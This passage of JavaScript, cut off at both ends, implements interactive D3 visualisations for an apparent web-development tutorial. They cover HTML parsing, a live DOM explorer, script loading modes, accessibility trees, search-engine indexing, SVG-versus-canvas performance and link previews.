    {a:10,z:12,tok:'Character: "Hi"',st:['html','body','h1'],nd:n3,cap:'Character tokens become a <b>Text node</b> inside the current node, the top of the stack.'},
    {a:12,z:17,tok:'EndTag: h1',st:['html','body'],nd:n3,cap:'<b>EndTag h1</b> pops h1 off the stack. The current node is body again.'},
    {a:17,z:20,tok:'StartTag: p',st:['html','body','p'],nd:n5,cap:'<b>StartTag p</b>: same routine. If a block element such as div arrived now, the spec would <b>auto-close this p</b> first.'},
    {a:20,z:24,tok:'Character: "Text"',st:['html','body','p'],nd:n6,cap:'Another text node, appended to p.'},
    {a:24,z:28,tok:'EndTag: p',st:['html','body'],nd:n6,cap:'p is popped. Throughout, the browser may already have painted the h1, because parsing is incremental.'},
    {a:28,z:35,tok:'EndTag: body',st:['html'],nd:n6,cap:'body closes. The insertion mode switches to "after body". Stray content after this point still gets moved into body.'},
    {a:35,z:35,tok:'EOF',st:[],nd:n6,cap:'End of file: the stack empties, the document is complete, deferred scripts run, then <b>DOMContentLoaded</b> fires.',t:3000}];
  const COL={doc:'var(--mute)',el:'var(--c1)',imp:'var(--c4)',txt:'var(--c2)'};
  stepPlayer(b,{h:420,states:S,render:(svg,s,d,W)=>{
    const wide=W>=560,fs=Math.min(15,(W-40)/(src.length*0.62)),cw=fs*0.602,sx=20;
    let g=svg.selectAll('g.src').data([0]).join('g').attr('class','src');
    g.selectAll('rect').data([0]).join('rect').attr('y',14).attr('height',fs+12).attr('rx',4).attr('fill','var(--c4)').attr('opacity',.35).transition().duration(d).attr('x',sx+s.a*cw-2).attr('width',Math.max(0,(s.z-s.a)*cw+4));
    const tx=g.selectAll('text').data([0]).join('text').attr('class','mono').attr('x',sx).attr('y',20+fs).attr('font-size',fs).style('font-family','JetBrains Mono,monospace');
    tx.selectAll('tspan').data([src.slice(0,s.z),src.slice(s.z)]).join('tspan').text(t=>t).attr('fill',(t,i)=>i?'var(--mute)':'var(--ink)').attr('font-weight',(t,i)=>i?400:600);
    const tg=svg.selectAll('g.tok').data([s.tok],k=>k).join(en=>{const e=en.append('g').attr('class','tok').attr('opacity',0);e.append('rect').attr('rx',14).attr('height',28).attr('fill','var(--band)');e.append('text').attr('fill','#fff').attr('font-size',13.5).attr('class','mono').style('font-family','JetBrains Mono,monospace').attr('y',19);e.transition().duration(d).attr('opacity',1);return e;},up=>up,ex=>ex.transition().duration(d/2).attr('opacity',0).remove());
    tg.attr('transform',`translate(${sx},${36+fs})`);tg.select('text').text(t=>'token → '+t).attr('x',12);tg.select('rect').attr('width',t=>('token → '+t).length*8.2+24);
    const top=wide?96+fs:88+fs;
    svg.selectAll('text.sth').data([0]).join('text').attr('class','sth').attr('x',sx).attr('y',top).attr('font-size',12.5).attr('fill','var(--mute)').text('Stack of open elements');
    const stk=svg.selectAll('g.stk').data(s.st,k=>k).join(en=>{const e=en.append('g').attr('class','stk').attr('opacity',0);e.append('rect').attr('width',wide?120:78).attr('height',28).attr('rx',6);e.append('text').attr('x',10).attr('y',19).attr('font-size',13).attr('class','mono').style('font-family','JetBrains Mono,monospace');return e;},up=>up,ex=>ex.transition().duration(d).attr('opacity',0).remove());
    stk.select('text').text(k=>k).attr('fill',(k,i)=>i===s.st.length-1?'#fff':'var(--ink)');
    stk.select('rect').attr('fill',(k,i)=>i===s.st.length-1?'var(--c3)':'var(--panel)').attr('stroke','var(--line)');
    stk.transition().duration(d).attr('opacity',1).attr('transform',(k,i)=>wide?`translate(${sx},${top+12+(s.st.length-1-i)*34})`:`translate(${sx+i*86},${top+10})`);
    const tx0=wide?170:20,ty0=wide?top:top+56,tw=W-tx0-20,th=420-ty0-30;
    const root=d3.stratify().id(n=>n.id).parentId(n=>n.p)(s.nd);d3.tree().size([tw,th-20]).separation((a,c)=>a.parent===c.parent?1:1.3)(root);
    const P=new Map(root.descendants().map(n=>[n.id,n]));
    svg.selectAll('path.lk').data(root.links(),l=>l.target.id).join(en=>en.append('path').attr('class','lk').attr('fill','none').attr('stroke','var(--line)').attr('stroke-width',2).attr('opacity',0),up=>up,ex=>ex.remove())
      .transition().duration(d).attr('opacity',1).attr('d',l=>`M${tx0+l.source.x},${ty0+l.source.y+14}C${tx0+l.source.x},${ty0+(l.source.y+l.target.y)/2} ${tx0+l.target.x},${ty0+(l.source.y+l.target.y)/2} ${tx0+l.target.x},${ty0+l.target.y-14}`);
    const nd=svg.selectAll('g.nd').data(root.descendants(),n=>n.id).join(en=>{const e=en.append('g').attr('class','nd').attr('opacity',0).attr('transform',n=>`translate(${tx0+(n.parent?n.parent.x:n.x)},${ty0+(n.parent?n.parent.y:n.y)})`);e.append('rect').attr('y',-14).attr('height',28).attr('rx',7);e.append('text').attr('y',5).attr('text-anchor','middle').attr('font-size',13).attr('class','mono').style('font-family','JetBrains Mono,monospace');return e;},up=>up,ex=>ex.remove());
    nd.select('rect').attr('x',n=>-nodeW(n.data.l)/2).attr('width',n=>nodeW(n.data.l)).attr('fill',n=>n.data.ty==='txt'?'var(--panel)':`color-mix(in srgb, ${COL[n.data.ty]} 18%, var(--panel))`).attr('stroke',n=>COL[n.data.ty]).attr('stroke-dasharray',n=>n.data.ty==='txt'?'4 3':null).attr('stroke-width',1.5);
    nd.select('text').text(n=>n.data.ty==='txt'||n.data.ty==='doc'?n.data.l:'<'+n.data.l+'>');
    nd.transition().duration(d).attr('opacity',1).attr('transform',n=>`translate(${tx0+n.x},${ty0+n.y})`);
  }});
};

VIZ.domlive=el=>{
  const b=hd(el,'Live DOM explorer: your browser’s real parser','Type any HTML. It’s parsed by the browser’s own HTML parser (DOMParser), and the resulting tree is drawn with D3. Amber means the parser added an element you never wrote; dashed means a text node.');
  if(!HAS_D3())return noD3(b);
  const P={valid:'<h1>Hello</h1>\n<p>Hi <b>there</b></p>',bad:'<p><div>Hi</div></p>',table:'<table><tr><td>A</td><td>B</td></tr></table>',links:'<a href="/a">One <a href="/b">Two</a></a>',form:'<form><form><input name="q"></form></form>'};
  const N={valid:'html, head and body are added even though you never wrote them.',bad:'The div closes the open p, and the stray </p> becomes a second empty p.',table:'tr is moved into an implied tbody.',links:'Nested links are illegal: the parser closes the first a before opening the second.',form:'Nested forms are ignored: the inner form tag is dropped.'};
  b.insertAdjacentHTML('beforeend',`<div class="ctrls"><span class="lbl">Presets</span>${Object.keys(P).map(k=>`<button class="btn" data-p="${k}">${{valid:'Valid',bad:'p > div',table:'table without tbody',links:'nested links',form:'nested forms'}[k]}</button>`).join('')}</div><textarea class="dl-in" spellcheck="false" aria-label="HTML to parse" style="width:100%;min-height:90px;font:14px/1.6 'JetBrains Mono',monospace;padding:10px 12px;border:1px solid var(--line);border-radius:10px;background:var(--bg);color:var(--ink)"></textarea><div class="anim" style="margin-top:10px"><svg width="100%"></svg></div><div class="step-note dl-n"></div>`);
  const ta=b.querySelector('.dl-in'),svg=d3.select(b.querySelector('svg')),note=b.querySelector('.dl-n'),fig=b.querySelector('.anim');
  ta.value=P.valid;let first=true,custom='';
  const draw=()=>{const s=ta.value,doc=new DOMParser().parseFromString(s,'text/html');let count=0;
    const wrote=t=>new RegExp('<'+t+'[\\s>]','i').test(s);
    const conv=(n,id)=>{count++;if(n.nodeType===3){const t=n.textContent.replace(/\s+/g,' ').trim();return{id,l:'"'+(t.length>14?t.slice(0,13)+'…':t)+'"',ty:'txt',children:[]};}
      if(n.nodeType===8)return{id,l:'<!-- -->',ty:'txt',children:[]};
      const tag=n.tagName.toLowerCase();const imp=['html','head','body','tbody'].includes(tag)&&!wrote(tag);
      const kids=[...n.childNodes].filter(c=>c.nodeType===1||c.nodeType===8||(c.nodeType===3&&c.textContent.trim()));
      return{id,l:'<'+tag+'>',ty:imp?'imp':'el',children:count>120?[]:kids.map((c,i)=>conv(c,id+'.'+i))};};
    const data=conv(doc.documentElement,'r');const root=d3.hierarchy(data);
    const W=fig.clientWidth||600,leaves=root.leaves().length,depth=root.height,H=Math.max(160,leaves*34+30);
    const colW=Math.min(150,(W-90)/Math.max(1,depth));d3.tree().size([H-30,colW*depth])(root);
    svg.attr('height',H);const ox=50,oy=15,dur=first?0:450;first=false;
    svg.selectAll('path').data(root.links(),l=>l.target.data.id).join(en=>en.append('path').attr('fill','none').attr('stroke','var(--line)').attr('stroke-width',2).attr('opacity',0),up=>up,ex=>ex.transition().duration(200).attr('opacity',0).remove())
      .transition().duration(dur).attr('opacity',1).attr('d',l=>`M${ox+l.source.y},${oy+l.source.x}C${ox+(l.source.y+l.target.y)/2},${oy+l.source.x} ${ox+(l.source.y+l.target.y)/2},${oy+l.target.x} ${ox+l.target.y},${oy+l.target.x}`);
    const g=svg.selectAll('g.n').data(root.descendants(),n=>n.data.id+n.data.l).join(en=>{const e=en.append('g').attr('class','n').attr('opacity',0).attr('transform',n=>`translate(${ox+n.y},${oy+n.x})`);e.append('rect').attr('y',-13).attr('height',26).attr('rx',7);e.append('text').attr('y',5).attr('text-anchor','middle').attr('font-size',12.5).style('font-family','JetBrains Mono,monospace');return e;},up=>up,ex=>ex.transition().duration(200).attr('opacity',0).remove());
    const C={el:'var(--c1)',imp:'var(--c4)',txt:'var(--c2)'};
    g.select('rect').attr('x',n=>-Math.min(colW-8,nodeW(n.data.l))/2).attr('width',n=>Math.min(colW-8,nodeW(n.data.l))).attr('fill',n=>n.data.ty==='txt'?'var(--panel)':`color-mix(in srgb, ${C[n.data.ty]} 18%, var(--panel))`).attr('stroke',n=>C[n.data.ty]).attr('stroke-dasharray',n=>n.data.ty==='txt'?'4 3':null).attr('stroke-width',1.5);
    g.select('text').text(n=>{const mx=Math.floor((colW-14)/7.2);return n.data.l.length>mx?n.data.l.slice(0,mx-1)+'…':n.data.l;}).attr('fill','var(--ink)');
    g.transition().duration(dur).attr('opacity',1).attr('transform',n=>`translate(${ox+n.y},${oy+n.x})`);
    note.textContent=(custom?N[custom]+' ':'')+`${root.descendants().length} nodes. Serialised back: `+doc.body.innerHTML.replace(/\s+/g,' ').slice(0,160);};
  let deb;ta.oninput=()=>{custom='';clearTimeout(deb);deb=setTimeout(draw,300);};
  b.querySelector('.ctrls').onclick=e=>{const t=e.target.closest('[data-p]');if(!t)return;ta.value=P[t.dataset.p];custom=t.dataset.p;draw();};
  const ro=new ResizeObserver(()=>{first=true;draw();});ro.observe(fig);
};

VIZ.scriptsanim=el=>{
  const b=hd(el,'Animated: race the parser','Choose a loading mode, then press Play. The playhead sweeps through about 1.2 seconds of page load. The mini page on the right fills in as HTML is parsed: watch it freeze while scripts block.');
  const D={
    classic:{p:[[0,30],[65,100]],f:[[30,55]],e:[[55,65]],d:100},
    async:{p:[[0,50],[60,100]],f:[[15,50]],e:[[50,60]],d:100},
    defer:{p:[[0,80]],f:[[15,45]],e:[[80,90]],d:92},
    module:{p:[[0,80]],f:[[15,32],[34,50]],e:[[80,90]],d:92}};
  let mode='classic',tp;
  segs(b,'Mode',[['classic','<script>'],['async','async'],['defer','defer'],['module','type="module"']],mode,v=>{mode=v;tp&&tp.replay();});
  const C={p:'var(--c1)',f:'var(--c2)',e:'var(--c3)'},L=[['p','HTML parse'],['f','Download'],['e','Execute']];
  const cov=(segs,T)=>segs.reduce((s,[a,z])=>s+Math.max(0,Math.min(T,z)-a),0);
  tp=timePlayer(b,{h:250,duration:6000,ms:1200,draw:(svg,t,W)=>{
    const d=D[mode],T=t*100,mini=W>=620,x0=104,x1=W-(mini?170:20),sx=v=>x0+(x1-x0)*v/100;
    svg.selectAll('text.ll').data(L).join('text').attr('class','ll').attr('x',12).attr('y',(l,i)=>48+i*52).attr('font-size',13).attr('fill','var(--mute)').text(l=>l[1]);
    svg.selectAll('rect.tr').data(L).join('rect').attr('class','tr').attr('x',x0).attr('y',(l,i)=>30+i*52).attr('width',x1-x0).attr('height',28).attr('rx',6).attr('fill','var(--panel)');
    const segsAll=L.flatMap((l,i)=>d[l[0]].map((s,j)=>({k:l[0]+j,i,c:C[l[0]],a:s[0],z:s[1]})));
    svg.selectAll('rect.sg').data(segsAll,s=>s.k).join('rect').attr('class','sg').attr('rx',6).attr('y',s=>30+s.i*52).attr('height',28).attr('fill',s=>s.c).attr('x',s=>sx(s.a)).attr('width',s=>Math.max(0,sx(Math.min(T,s.z))-sx(s.a)));
    const dcl=T>=d.d;
    svg.selectAll('g.dcl').data([0]).join(en=>{const e=en.append('g').attr('class','dcl');e.append('line').attr('stroke','var(--acc)').attr('stroke-dasharray','5 4').attr('stroke-width',2);e.append('text').attr('font-size',12.5).attr('fill','var(--acc)').attr('text-anchor','end');return e;})
      .attr('opacity',dcl?1:0.15).call(g=>{g.select('line').attr('x1',sx(d.d)).attr('x2',sx(d.d)).attr('y1',22).attr('y2',190);g.select('text').attr('x',sx(d.d)-4).attr('y',210).text('DOMContentLoaded');});
    svg.selectAll('line.ph').data([0]).join('line').attr('class','ph').attr('stroke','var(--ink)').attr('stroke-width',1.5).attr('x1',sx(T)).attr('x2',sx(T)).attr('y1',18).attr('y2',190);
    const pf=cov(d.p,T)/cov(d.p,100),blocked=T<100&&!d.p.some(([a,z])=>T>=a&&T<z)&&T>0&&T<d.p[d.p.length-1][1];
    if(mini){const mx=W-150,lines=10;
      svg.selectAll('rect.pg').data([0]).join('rect').attr('class','pg').attr('x',mx).attr('y',24).attr('width',130).attr('height',170).attr('rx',8).attr('fill','var(--panel)').attr('stroke',blocked?'var(--acc)':'var(--line)').attr('stroke-width',blocked?2:1);
      svg.selectAll('rect.ln').data(d3.range(lines)).join('rect').attr('class','ln').attr('x',mx+12).attr('y',(k)=>38+k*15).attr('height',8).attr('rx',3).attr('width',k=>k===0?70:k%3===2?60:100).attr('fill',k=>k===0?'var(--c1)':'var(--line)').attr('opacity',k=>k/lines<pf?1:0.12);
      svg.selectAll('text.bl').data([0]).join('text').attr('class','bl').attr('x',mx+65).attr('y',212).attr('text-anchor','middle').attr('font-size',12.5).attr('fill',blocked?'var(--acc)':'var(--mute)').text(blocked?'parser blocked':'page '+Math.round(pf*100)+'% parsed');}
  },caption:t=>{const d=D[mode],T=t*100;const inP=d.p.some(([a,z])=>T>=a&&T<z),inF=d.f.some(([a,z])=>T>=a&&T<z),inE=d.e.some(([a,z])=>T>=a&&T<z);
    if(T>=99.5)return mode==='classic'||mode==='async'?'Done. Notice the gap in the purple bar: those milliseconds of parsing were lost to the script.':'Done. Parsing never stopped, and the script ran at the end, in order.';
    if(inE&&!inP)return '<b>Executing the script.</b> Parsing is paused while it runs, because JS can change the DOM.';
    if(inE)return '<b>Executing.</b>';
    if(inF&&!inP)return '<b>Parser blocked.</b> It found a classic script and must wait for the download before it can continue. Nothing new can render.';
    if(inF&&inP)return '<b>Downloading in parallel.</b> The parser keeps building the DOM while the script downloads.';
    if(inP)return '<b>Parsing HTML</b> and building the DOM incrementally.';
    return 'Parsing has finished; waiting on deferred work.';}});
};

VIZ.a11ytree=el=>{
  const b=hd(el,'Animated: DOM to accessibility tree','Step through each element and see what assistive technology receives. Compare "div soup" with semantic HTML.');
  const DS={sem:[['<header>',0,'banner landmark'],['<nav aria-label="Primary">',1,'navigation "Primary"'],['<a href="/">Home</a>',2,'link "Home" · focusable'],['<main>',0,'main landmark'],['<h1>Orders</h1>',1,'heading, level 1 "Orders"'],['<button>Export</button>',1,'button "Export" · focusable'],['<img alt="Sales chart">',1,'image "Sales chart"'],['<footer>',0,'contentinfo landmark']],
    soup:[['<div class="header">',0,null],['<div class="nav">',1,null],['<span onclick=…>Home</span>',2,'text "Home" · not a link, not focusable'],['<div class="main">',0,null],['<div class="title">Orders</div>',1,'text "Orders" · not a heading'],['<div onclick=…>Export</div>',1,'text "Export" · not a button'],['<img src="chart.png">',1,'image "chart.png" (file name read out)'],['<div class="footer">',0,null]]};
  let mode='soup';const host=document.createElement('div');
  segs(b,'Markup',[['soup','Div soup'],['sem','Semantic HTML']],mode,v=>{mode=v;build();});b.appendChild(host);
  const build=()=>{host.innerHTML='';const D=DS[mode];
    const states=[{n:-1,cap:'Left: the DOM you wrote. Right: what a screen reader can perceive. Press Play.'}].concat(D.map((r,i)=>({n:i,cap:r[2]?`<b class="mono">${esc(r[0])}</b> is exposed as <b>${esc(r[2])}</b>.`:`<b class="mono">${esc(r[0])}</b> is a <b>generic</b> container. It isn’t exposed, so a screen reader can’t jump to it.`,t:1800})));
    const ex=D.filter(r=>r[2]).length,lm=D.filter(r=>r[2]&&/landmark|navigation/.test(r[2])).length,foc=D.filter(r=>r[2]&&/· focusable/.test(r[2])).length;
    states.push({n:D.length,cap:mode==='sem'?`Result: <b>${lm} landmarks</b>, a heading to jump to, <b>${foc} focusable controls</b> with names. Fully navigable.`:`Result: <b>0 landmarks, 0 headings, 0 focusable controls</b>. A keyboard user can’t reach Home or Export at all, and the image is announced by its file name.`,t:3500});
    stepPlayer(host,{h:D.length*34+60,states,render:(svg,s,d,W)=>{
      const lx=14,rx=Math.max(W*0.52,W-300),rowY=i=>44+i*34,narrow=W<560,fs=narrow?11.5:13;
      svg.selectAll('text.hd').data(narrow?['DOM','Accessibility tree']:['DOM (what you wrote)','Accessibility tree (what AT gets)']).join('text').attr('class','hd').attr('x',(t,i)=>i?rx:lx).attr('y',22).attr('font-size',12.5).attr('font-weight',700).attr('fill','var(--mute)').text(t=>t);
      const L=svg.selectAll('g.dn').data(D,r=>mode+r[0]).join(en=>{const e=en.append('g').attr('class','dn');e.append('rect').attr('height',26).attr('rx',6);e.append('text').attr('y',17).style('font-family','JetBrains Mono,monospace');return e;});
      L.attr('transform',(r,i)=>`translate(${lx+r[1]*(narrow?10:18)},${rowY(i)-17})`);
      L.select('rect').attr('width',(r)=>Math.min(rx-lx-30-r[1]*18,r[0].length*(fs*0.62)+16)).attr('fill',(r,i)=>i===s.n?'color-mix(in srgb, var(--c4) 30%, var(--panel))':'var(--panel)').attr('stroke',(r,i)=>i<=s.n&&!r[2]?'var(--bad)':'var(--line)');
      L.select('text').attr('x',8).attr('font-size',fs).text(r=>{const mx=Math.floor((rx-lx-46-r[1]*18)/(fs*0.62));return r[0].length>mx?r[0].slice(0,mx-1)+'…':r[0];}).attr('fill',(r,i)=>i<=s.n&&!r[2]?'var(--mute)':'var(--ink)').attr('text-decoration',(r,i)=>i<=s.n&&!r[2]?'line-through':null);
      const vis=D.map((r,i)=>({r,i})).filter(o=>o.r[2]&&o.i<=s.n);
      const R=svg.selectAll('g.an').data(vis,o=>mode+o.i).join(en=>{const e=en.append('g').attr('class','an').attr('opacity',0).attr('transform',o=>`translate(${rx+20},${rowY(o.i)-17})`);e.append('rect').attr('height',26).attr('rx',13);e.append('text').attr('y',17).attr('x',10).attr('font-size',fs);return e;},up=>up,ex=>ex.remove());
      R.select('rect').attr('width',o=>Math.min(W-rx-10,o.r[2].length*(fs*0.56)+20)).attr('fill',o=>/not|file/.test(o.r[2])?'color-mix(in srgb, var(--bad) 14%, var(--panel))':'color-mix(in srgb, var(--c2) 18%, var(--panel))').attr('stroke',o=>/not|file/.test(o.r[2])?'var(--bad)':'var(--c2)');
      R.select('text').text(o=>{const mx=Math.floor((W-rx-24)/(fs*0.56));return o.r[2].length>mx?o.r[2].slice(0,mx-1)+'…':o.r[2];}).attr('fill','var(--ink)');
      R.transition().duration(d).attr('opacity',1).attr('transform',o=>`translate(${rx},${rowY(o.i)-17})`);
      svg.selectAll('path.cn').data(vis,o=>mode+o.i).join(en=>en.append('path').attr('class','cn').attr('fill','none').attr('stroke','var(--c2)').attr('stroke-width',1.5).attr('opacity',0),up=>up,ex=>ex.remove())
        .attr('d',o=>{const y=rowY(o.i)-4,x1=lx+o.r[1]*18+Math.min(rx-lx-30-o.r[1]*18,o.r[0].length*(fs*0.62)+16)+4;return `M${x1},${y}C${(x1+rx)/2},${y} ${(x1+rx)/2},${y} ${rx-4},${y}`;}).transition().duration(d).attr('opacity',.8);
    }});};
  build();
};

VIZ.crawler=el=>{
  const b=hd(el,'Animated: how a page gets indexed','Follow a URL through Google’s pipeline. Switch between client-side rendering and server-side rendering to compare what gets indexed, and when.');
  const ST=['URL found','Crawl: fetch HTML','Index wave 1','Render queue','Headless Chrome','Index wave 2','In search results'];
  let mode='csr';const host=document.createElement('div');
  segs(b,'Rendering',[['csr','Client-side (CSR)'],['ssr','Server-side (SSR/SSG)']],mode,v=>{mode=v;build();});b.appendChild(host);
  const CAP={csr:['Googlebot finds the URL through a link or the sitemap and adds it to the crawl queue.','It fetches the HTML. With CSR, that’s an almost empty shell: <span class="mono">&lt;div id="root"&gt;&lt;/div&gt;</span> plus script tags.','Wave 1 indexes the HTML as fetched: just the title and maybe a meta description. <b>No product content yet.</b>','The page waits in the render queue for spare rendering capacity. This can take seconds or much longer.','Evergreen headless Chromium runs your JS bundle and API calls, and produces the rendered DOM. Slow APIs or errors mean missing content.','Wave 2 indexes the rendered content. Only now are your products searchable on Google. Bing, social bots and most AI crawlers <b>never</b> reach this step.','The page appears in results, later and less reliably than an SSR page would.'],
    ssr:['Googlebot finds the URL through a link or the sitemap.','It fetches the HTML, and with SSR or SSG the HTML already contains the full content, links and meta tags.','Wave 1 indexes everything straight away. Every crawler that fetches HTML sees the same content.','Rendering still happens (for layout and lazy content), but nothing critical depends on it.','Headless Chrome confirms the page; hydration JS isn’t needed for indexing.','Wave 2 adds little. The content was already indexed.','In results quickly, and consistently across search engines and link-preview bots.']};
  const IDX={csr:['','','title only','title only','title only','full content','full content'],ssr:['','','full content','full content','full content','full content','full content']};
  const build=()=>{host.innerHTML='';
    stepPlayer(host,{h:330,states:ST.map((s,i)=>({i,cap:CAP[mode][i],t:i===3&&mode==='csr'?3200:2000})),render:(svg,s,d,W)=>{
      const cols=W>=720?4:W>=440?3:2,bw=Math.min(170,(W-30-(cols-1)*18)/cols),bh=52,gx=18,gy=34;
      const pos=i=>{const r=Math.floor(i/cols),c0=i%cols,c=r%2?cols-1-c0:c0;return{x:15+c*(bw+gx),y:20+r*(bh+gy)};};
      const rows=Math.ceil(ST.length/cols),boxBottom=20+rows*(bh+gy)-gy;
      svg.attr('height',boxBottom+90);d3.select(svg.node().parentNode).style('height',(boxBottom+90)+'px');
      const pts=ST.map((x,i)=>{const p=pos(i);return[p.x+bw/2,p.y+bh/2];});
      svg.selectAll('path.rt').data([0]).join('path').attr('class','rt').attr('fill','none').attr('stroke','var(--line)').attr('stroke-width',3).attr('d',d3.line()(pts));
      const done=pts.slice(0,s.i+1);
      svg.selectAll('path.rd').data([0]).join('path').attr('class','rd').attr('fill','none').attr('stroke','var(--c2)').attr('stroke-width',3).transition().duration(d).attr('d',done.length>1?d3.line()(done):'M0,0');
      const g=svg.selectAll('g.st').data(ST).join(en=>{const e=en.append('g').attr('class','st');e.append('rect').attr('rx',10);e.append('text').attr('text-anchor','middle').attr('font-size',13).attr('font-weight',600);e.append('text').attr('class','sub').attr('text-anchor','middle').attr('font-size',11.5);return e;});
      g.attr('transform',(x,i)=>{const p=pos(i);return`translate(${p.x},${p.y})`;});
      g.select('rect').attr('width',bw).attr('height',bh).transition().duration(d).attr('fill',(x,i)=>i===s.i?'var(--band)':i<s.i?'color-mix(in srgb, var(--c2) 16%, var(--panel))':'var(--panel)').attr('stroke',(x,i)=>i===3&&mode==='csr'?'var(--c4)':'var(--line)');
      g.select('text').attr('x',bw/2).attr('y',22).text(x=>x).attr('fill',(x,i)=>i===s.i?'#fff':'var(--ink)').attr('font-size',bw<130?11.5:13);
      g.select('text.sub').attr('x',bw/2).attr('y',40).text((x,i)=>i===3?(mode==='csr'?'wait: s → days':'not critical'):i===2||i===5?'indexed: '+IDX[mode][i]:'').attr('fill',(x,i)=>i===s.i?'#c8d2ef':'var(--mute)');
      svg.selectAll('circle.tk').data([0]).join('circle').attr('class','tk').attr('r',9).attr('fill','var(--c3)').attr('stroke','#fff').attr('stroke-width',2).transition().duration(d).attr('cx',pts[s.i][0]).attr('cy',pos(s.i).y-2);
      const ix=IDX[mode][s.i]||'nothing yet';
      svg.selectAll('g.ix').data([0]).join(en=>{const e=en.append('g').attr('class','ix');e.append('rect').attr('rx',10).attr('height',46);e.append('text').attr('x',14).attr('y',19).attr('font-size',12.5).attr('fill','var(--mute)').text('What Google can show for this page');e.append('text').attr('class','v').attr('x',14).attr('y',37).attr('font-size',14).attr('font-weight',700);return e;})
        .attr('transform',`translate(15,${boxBottom+24})`).call(e=>{e.select('rect').attr('width',W-30).attr('fill','var(--panel)').attr('stroke','var(--line)');e.select('text.v').text(ix==='title only'?'Only the <title>: product names, prices and text are missing':ix==='full content'?'Full content: titles, text, links, structured data':'Nothing indexed yet').attr('fill',ix==='full content'?'var(--ok)':ix==='title only'?'var(--bad)':'var(--ink)');});
    }});};
  build();
};

VIZ.svgcanvas=el=>{
  const b=hd(el,'Race: SVG (D3) vs canvas','Pick a number of points, then render and animate with each technique. The timings and frame rates are measured live on your device.');
  if(!HAS_D3())return noD3(b);
  let n=5000;
  b.insertAdjacentHTML('beforeend',`<label class="lbl">Points: <b class="sc-n">5,000</b><input type="range" class="sc-r" min="500" max="40000" step="500" value="5000"></label>
  <div class="ctrls"><button class="btn pri" data-a="race">Run the race</button><span class="lbl">Each side draws, then animates for 2 seconds.</span></div>
  <div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,300px),1fr));gap:12px"><div><p class="lbl" style="margin:0 0 4px"><b>SVG</b> · one DOM node per point</p><div class="anim sc-s" style="height:220px"><svg width="100%" height="220"></svg></div><div class="metric sc-ms"></div></div><div><p class="lbl" style="margin:0 0 4px"><b>Canvas</b> · one bitmap</p><div class="anim sc-c" style="height:220px"><canvas style="width:100%;height:220px;display:block"></canvas></div><div class="metric sc-mc"></div></div></div><div class="step-note sc-note">Press "Run the race". With 20,000+ points, SVG usually drops to a few frames per second while canvas stays smooth.</div>`);
  const svgEl=b.querySelector('.sc-s svg'),cv=b.querySelector('canvas'),ctx=cv.getContext('2d');
  b.querySelector('.sc-r').oninput=e=>{n=+e.target.value;b.querySelector('.sc-n').textContent=n.toLocaleString('en-IN');};
  const pts=()=>d3.range(n).map(()=>[Math.random(),Math.random()]);
  const anim=(step,done)=>{let f=0;const t0=performance.now();const loop=()=>{step(f++);if(performance.now()-t0<2000)requestAnimationFrame(loop);else done(f/((performance.now()-t0)/1000));};requestAnimationFrame(loop);};
  const met=(box,ms,fps)=>{box.innerHTML=`<div><span>First render</span><b>${ms.toFixed(0)} ms</b></div><div><span>Animation</span><b style="color:${fps<30?'var(--bad)':'var(--ok)'}">${fps==null?'…':fps.toFixed(0)+' fps'}</b></div>`;};
  b.querySelector('[data-a=race]').onclick=async()=>{const P=pts(),W=svgEl.clientWidth,H=220;const btn=b.querySelector('[data-a=race]');btn.disabled=true;
    b.querySelector('.sc-note').textContent='Running SVG…';
    const sel=d3.select(svgEl);sel.selectAll('*').remove();
    let t=performance.now();const cs=sel.selectAll('circle').data(P).join('circle').attr('r',1.6).attr('fill','#3b4fd8').attr('cx',p=>p[0]*W).attr('cy',p=>p[1]*H);svgEl.getBoundingClientRect();const sms=performance.now()-t;met(b.querySelector('.sc-ms'),sms,null);
    await new Promise(r=>setTimeout(r,60));
    anim(f=>{cs.attr('cx',p=>(p[0]*W+Math.sin(f/10+p[1]*6)*6)).attr('cy',p=>p[1]*H+Math.cos(f/10+p[0]*6)*6);},fps=>{met(b.querySelector('.sc-ms'),sms,fps);sel.selectAll('*').remove();
      b.querySelector('.sc-note').textContent='Running canvas…';const dpr=window.devicePixelRatio||1,CW=cv.clientWidth;cv.width=CW*dpr;cv.height=H*dpr;ctx.setTransform(dpr,0,0,dpr,0,0);
      const paint=f=>{ctx.clearRect(0,0,CW,H);ctx.fillStyle='#14a3a3';ctx.beginPath();for(const p of P){const x=p[0]*CW+Math.sin(f/10+p[1]*6)*6,y=p[1]*H+Math.cos(f/10+p[0]*6)*6;ctx.moveTo(x+1.6,y);ctx.arc(x,y,1.6,0,6.283);}ctx.fill();};
      const t2=performance.now();paint(0);const cms=performance.now()-t2;met(b.querySelector('.sc-mc'),cms,null);
      anim(paint,fps2=>{met(b.querySelector('.sc-mc'),cms,fps2);btn.disabled=false;b.querySelector('.sc-note').textContent=`SVG: ${fps.toFixed(0)} fps, canvas: ${fps2.toFixed(0)} fps with ${n.toLocaleString('en-IN')} points. SVG pays for style, layout and paint of every node; canvas just repaints pixels.`;});});
  };
};

VIZ.ogpreview=el=>{
  const b=hd(el,'Link preview builder','Edit the head tags and see how Google and a chat app would render your link. Character counters warn when text will be truncated.');
  const v={t:'Running shoes for flat feet · Stride',d:'Lightweight, cushioned running shoes designed for overpronation. Free delivery across India and 30-day returns.',u:'https://stride.in/shoes/flat-feet',s:'Stride',c:'#0b7c88'};
  b.insertAdjacentHTML('beforeend',`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(min(100%,300px),1fr));gap:16px"><div class="og-f" style="display:grid;gap:8px">
  <label class="lbl">&lt;title&gt; <span class="og-tc"></span><input type="text" data-k="t"></label>
  <label class="lbl">meta description <span class="og-dc"></span><textarea data-k="d" rows="3" style="width:100%;font:15px inherit;padding:9px 12px;border:1px solid var(--line);border-radius:9px;background:var(--bg);color:var(--ink)"></textarea></label>
  <label class="lbl">canonical / og:url<input type="text" data-k="u"></label>
  <label class="lbl">og:site_name<input type="text" data-k="s"></label>
  <div class="ctrls"><span class="lbl">og:image colour</span>${['#0b7c88','#e0115f','#3b4fd8','#e8a200'].map(c=>`<button class="btn" data-c="${c}" style="width:40px;background:${c}" aria-label="Image colour ${c}"></button>`).join('')}</div></div>
  <div><p class="lbl" style="margin:0 0 6px">Google result</p><div class="og-g" style="background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:14px 16px;font-family:arial,sans-serif"></div>
